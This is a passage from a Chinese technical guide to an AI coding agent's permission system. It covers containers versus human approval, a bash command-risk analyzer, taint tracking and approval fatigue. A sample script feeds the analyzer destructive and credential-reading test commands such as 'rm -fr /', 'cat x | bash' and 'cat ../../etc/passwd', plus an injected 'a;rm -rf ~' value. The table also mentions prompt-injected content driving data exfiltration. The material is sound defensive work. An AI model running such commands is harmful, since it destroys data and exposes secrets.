上面那张“分析器绕过”表就是例证；他建议把 Agent 放进容器里以“YOLO”方式运行，`permission-gate` 只作为示例扩展存在，
project trust 也只决定加载哪些项目资源，不是安全边界（本项目的工作区信任决定读到的内容算不算污点，见 [19 章](/governance/security#项目指令文件-独立通道和工作区信任)）。

两种立场并不矛盾，它们防的是不同的东西：

| 风险 | 容器能否兜住 | 权限 / 人审能否兜住 |
|---|---|---|
| 删除、改坏本地文件 | 能（容器销毁、快照回滚） | 部分（分析器有绕过） |
| 读取宿主机密钥 | 能（密钥不挂进容器） | 部分（基线规则 + 剥离环境变量） |
| 发出去的邮件、推送到远端的代码、调用的生产 API | **不能**，副作用已离开容器 | 能，在动作发生之前 |
| 用注入内容驱动 Agent 外发数据 | 需要出口管控配合 | 污点升级 + 人审 |
| 审批疲劳导致的盲批 | 不涉及 | 会让这一层失效 |

结论是分工：**容器约束本地动作的影响范围，权限与人审守住不可逆的外部动作和凭据。**
在本地开发、副作用局限在工作区的场景里，pi 的做法成本最低；一旦 Agent 能触达生产系统、对外发消息、动用真实凭据，
“动作发生之前由人确认”就是容器替代不了的。本项目的 bypass 模式注释写着“只应在隔离沙箱中使用”，表达的是同一个分工。

## 动手验证

```bash
# 权限相关单元测试：命令分析 15 条、规则优先级、防搭便车、四种模式、污点、会话授权、改参复检
uv run pytest tests/test_policy.py -q
uv run pytest tests/test_cancel.py::test_cancel_during_approval_wait -q

# 包装命令与递归分析（参数化用例）、灾难性命令与凭证位置全模式拒绝、工作区外读取需确认、网络输出污点持久化、
# 改参重跑 PreToolUse、审批 diff 预览、sandbox-exec 档位（非 macOS 自动跳过）
uv run pytest tests/test_security.py -q -k "analyzer or catastrophic or credential or sandbox or outside_read or taints or rerun_pre_tool or diff_preview"

# 命令风险分析表、四模式判定矩阵、审批人改参后批准
uv run python examples/05_hooks_permissions.py
```

自己试一试命令分析器（把 `/tmp/ws` 换成任意目录）：

```python
from flywhl_harness.policy.bash_analyzer import analyze

for cmd in ["git status && git diff", "ls 'a;rm -rf ~'", "rm -fr /", "echo hi > /tmp/ws/out.txt",
            "cat x | bash", "env rm -rf ~", "bash -c 'git status'", "cat ~/.bashrc", "curl -s https://example.com",
            "cat ../../etc/passwd"]:
    a = analyze(cmd, "/tmp/ws")
    print(f"{cmd:32} {a.level:9} catastrophic={a.catastrophic} network={a.network} {a.reasons[:1]}")
```

在 Web UI 里观察人审：`flywhl serve -w playground`，会话页头的权限模式保持“默认”（default），输入“创建 hello.py”，
会出现审批卡片；修改卡片里的参数后批准，确认实际写入的是修改后的版本；再选一次“本会话总是允许”，观察 notice 里生成的授权规则。

## 小结

- 权限是纵深防御中的一层：模式给默认姿态，规则做显式声明，命令分析细化 bash，污点做动态升级，沙箱兜底。
- 灾难性命令（删根/家目录、格式化、写块设备、fork 炸弹）在一切规则与模式之前直接 deny，bypass 也放不过。
- bash 碰到凭证位置同样任何模式都 deny，与文件工具结论一致；只拒绝误报少的凭证档，线索档维持确认。
  字符串匹配挡不住刻意混淆，那一层交给 sandbox-exec 档位。
- 规则按 deny → ask → allow 先命中者生效；bash 的 allow 必须覆盖每一段，防止复合命令搭便车。
- 命令分析器用词法切分和逐段分级代替正则：剥包装命令、递归分析 `sh -c`/`eval`、工作区外路径即使只读也要确认，
  无法静态分析的一律保守；剩下的绕过依赖运行时状态（变量、脚本内容），它不是安全边界。
- 污点来自网络命令、联网工具、未声明封闭的 MCP 工具、被污染的子代理和没信任过的工作区，写入会话元数据，暂停恢复后依然有效。
- 人审的要点：持久化的审批对象、waiting_human 状态、超时默认拒绝、CAS 只决定一次、改参后重新校验与判定并重跑 PreToolUse、
  拒绝理由回灌、审批真实参数和 diff 预览而非模型描述。
- 会话授权与规则用来对抗审批疲劳，审批率、批准率、等待时长、重复审批次数让疲劳可以被度量。
- 容器约束本地影响范围，权限与人审守住不可逆的外部动作，两者分工而非二选一。

下一章看兜底的那一层：[18 Workspace 与沙箱](/governance/workspace-sandbox)。
